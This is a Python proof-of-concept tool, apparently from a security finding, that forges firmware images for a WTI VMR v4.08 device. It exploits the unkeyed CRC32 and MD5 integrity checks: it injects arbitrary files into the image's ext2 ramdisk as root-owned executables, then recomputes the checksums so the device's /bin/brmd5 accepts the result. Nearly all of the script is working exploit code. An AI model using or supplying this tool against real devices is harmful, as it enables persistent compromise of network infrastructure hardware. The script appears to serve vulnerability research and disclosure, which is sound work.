#!/usr/bin/env python3
"""B09-02 (WTI VMR v4.08) - forge a vendor-looking firmware image that /bin/brmd5 accepts.

The image is a U-Boot legacy multi-file uImage (zImage.gz + ext2 ramdisk.gz + DTB) followed by a
112-byte WTI trailer of seven 16-byte fields:

    UARTINTEL******* | VERSIONLOCK*2309 | v4.08*********** | FLASHW5R0******* |
    FLASH8BIT******* | <16 raw bytes: MD5 of everything before this field> | VMR***********1A

Every value the device checks (uImage CRC32s, the MD5, unit type, version, flash flags) is written
by whoever builds the file - no key is involved. This tool re-packs the container after replacing
files in the ext2 ramdisk, re-computes the CRC32s and the MD5 trailer, and writes a new image.
Without --put/--unittype the output is byte-identical to the input.

usage: python3 -I forge_image.py <orig.img> <out.img> [--put HOSTFILE:GUESTPATH ...]
                                [--unittype TAG16] [--keep-md5] [--scratch DIR]
  --put HOSTFILE:GUESTPATH  replace (or add) a file inside the ext2 ramdisk (debugfs)
  --unittype TAG16          16-byte unit-type trailer field (default: copy of the original)
  --keep-md5                do NOT re-compute the MD5 trailer (negative control)
  --scratch DIR             working directory for the unpacked ramdisk (default: <out>.parts)
"""
import argparse
import gzip
import re
import hashlib
import os
import struct
import subprocess
import zlib

TRAILER = 112


def split(data):
    """-> ([blob, blob, blob] incl. alignment padding, trailer bytes)."""
    magic, _hcrc, _time, size, _load, _ep, _dcrc, _os, _arch, typ, _comp = struct.unpack_from(">7I4B", data, 0)
    assert magic == 0x27051956 and typ == 4, "not a multi-file uImage"
    lengths = struct.unpack_from(">4I", data, 64)
    assert lengths[3] == 0, "unexpected 4th sub-image"
    off, blobs = 80, []
    for i, want in enumerate(lengths[:3]):
        padded = (want + 3) & ~3 if i < 2 else want   # sub-images are 4-byte aligned, except the last
        blobs.append(data[off:off + padded])          # alignment bytes are kept as they are
        off += padded
    trailer_at = off
    assert trailer_at == 64 + size, (trailer_at, size)
    assert len(data) - trailer_at == TRAILER, "unexpected trailer size"
    return blobs, data[trailer_at:]


def is_gzip(b):
    return b[:2] == b"\x1f\x8b"


def strip_padding(blob):
    """Length of the gzip member / dtb inside an aligned blob."""
    if not is_gzip(blob):
        return len(blob)
    d = zlib.decompressobj(31)
    d.decompress(blob)
    return len(blob) - len(d.unused_data)


def patch_ext2(ext2_path, puts, log_dir):
    cmds = []
    for host, guest in puts:
        guest = "/" + guest.lstrip("/")
        mode = 0o100755
        stat = subprocess.run(["debugfs", "-R", f"stat {guest}", ext2_path], capture_output=True, text=True).stdout
        m = re.search(r"Inode:\s+\d+.*?Mode:\s+([0-7]+)", stat)   # keep mode/owner of a replaced file
        if m:
            mode = 0o100000 | int(m.group(1), 8)
            cmds.append(f"rm {guest}")
        cmds += [f"write {host} {guest}", f"sif {guest} mode 0{mode:o}", f"sif {guest} uid 0", f"sif {guest} gid 0"]
    cmd_file = os.path.join(log_dir, "debugfs.cmds")
    with open(cmd_file, "w") as f:
        f.write("\n".join(cmds) + "\n")
    r = subprocess.run(["debugfs", "-w", "-f", cmd_file, ext2_path], capture_output=True, text=True)
    with open(os.path.join(log_dir, "debugfs.log"), "w") as f:
        f.write(r.stdout + r.stderr)
    if r.returncode != 0:
        raise SystemExit(f"debugfs failed: {r.stderr[-400:]}")


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("orig")
    ap.add_argument("out")
    ap.add_argument("--put", action="append", default=[])
    ap.add_argument("--unittype", default=None)
    ap.add_argument("--keep-md5", action="store_true")
    ap.add_argument("--scratch", default=None)
    a = ap.parse_args()
    os.umask(0o022)
    data = open(a.orig, "rb").read()
    blobs, trailer = split(data)
    fields = [bytearray(trailer[i:i + 16]) for i in range(0, TRAILER, 16)]
    scratch = a.scratch or a.out + ".parts"
    os.makedirs(scratch, exist_ok=True)
    puts = [p.split(":", 1) for p in a.put]
    if puts:
        raw_path = os.path.join(scratch, "ramdisk.ext2")
        raw = gzip.decompress(blobs[1])
        open(raw_path, "wb").write(raw)
        patch_ext2(raw_path, puts, scratch)
        z = zlib.compressobj(6, zlib.DEFLATED, 31)
        new = z.compress(open(raw_path, "rb").read()) + z.flush()
        blobs[1] = new + b"\0" * (-len(new) % 4)
        print(f"ramdisk re-packed: {len(new)} bytes gzip, {len(puts)} file(s) written: "
              + ", ".join("/" + g.lstrip('/') for _, g in puts))
    if a.unittype is not None:
        tag = a.unittype.encode("latin1")
        assert len(tag) == 16, "--unittype must be exactly 16 bytes"
        fields[6] = bytearray(tag)
    lengths = [strip_padding(blobs[0]), strip_padding(blobs[1]), len(blobs[2])]
    size = 16 + sum(len(b) for b in blobs)
    head = bytearray(data[:64])            # only ih_size(12), ih_dcrc(24) and ih_hcrc(4) are rewritten
    table = struct.pack(">3I", *lengths) + b"\0" * 4
    struct.pack_into(">I", head, 12, size)                                   # ih_size
    struct.pack_into(">I", head, 24, zlib.crc32(table + b"".join(blobs)) & 0xFFFFFFFF)  # ih_dcrc
    struct.pack_into(">I", head, 4, 0)
    struct.pack_into(">I", head, 4, zlib.crc32(bytes(head)) & 0xFFFFFFFF)  # ih_hcrc
    body = bytes(head) + table + b"".join(blobs)
    meta = b"".join(bytes(f) for f in fields[:5])
    if not a.keep_md5:
        fields[5] = hashlib.md5(body + meta).digest()
    out = body + meta + bytes(fields[5]) + bytes(fields[6])
    open(a.out, "wb").write(out)
    hcrc, dcrc = struct.unpack_from(">I", head, 4)[0], struct.unpack_from(">I", head, 24)[0]
    print(f"wrote {a.out}: {len(out)} bytes (uImage data size {size}, hcrc 0x{hcrc:08x}, dcrc 0x{dcrc:08x})")
    print("trailer: " + " | ".join(bytes(f).decode("latin1") for f in fields[:5])
          + f" | md5={bytes(fields[5]).hex()} | {bytes(fields[6]).decode('latin1')}")
    print(f"md5(file[:-32]) = {hashlib.md5(out[:-32]).hexdigest()} "
          f"({'stale - negative control' if a.keep_md5 else 'matches trailer'})")
    print(f"sha256 = {hashlib.sha256(out).hexdigest()}")


if __name__ == "__main__":
    main()
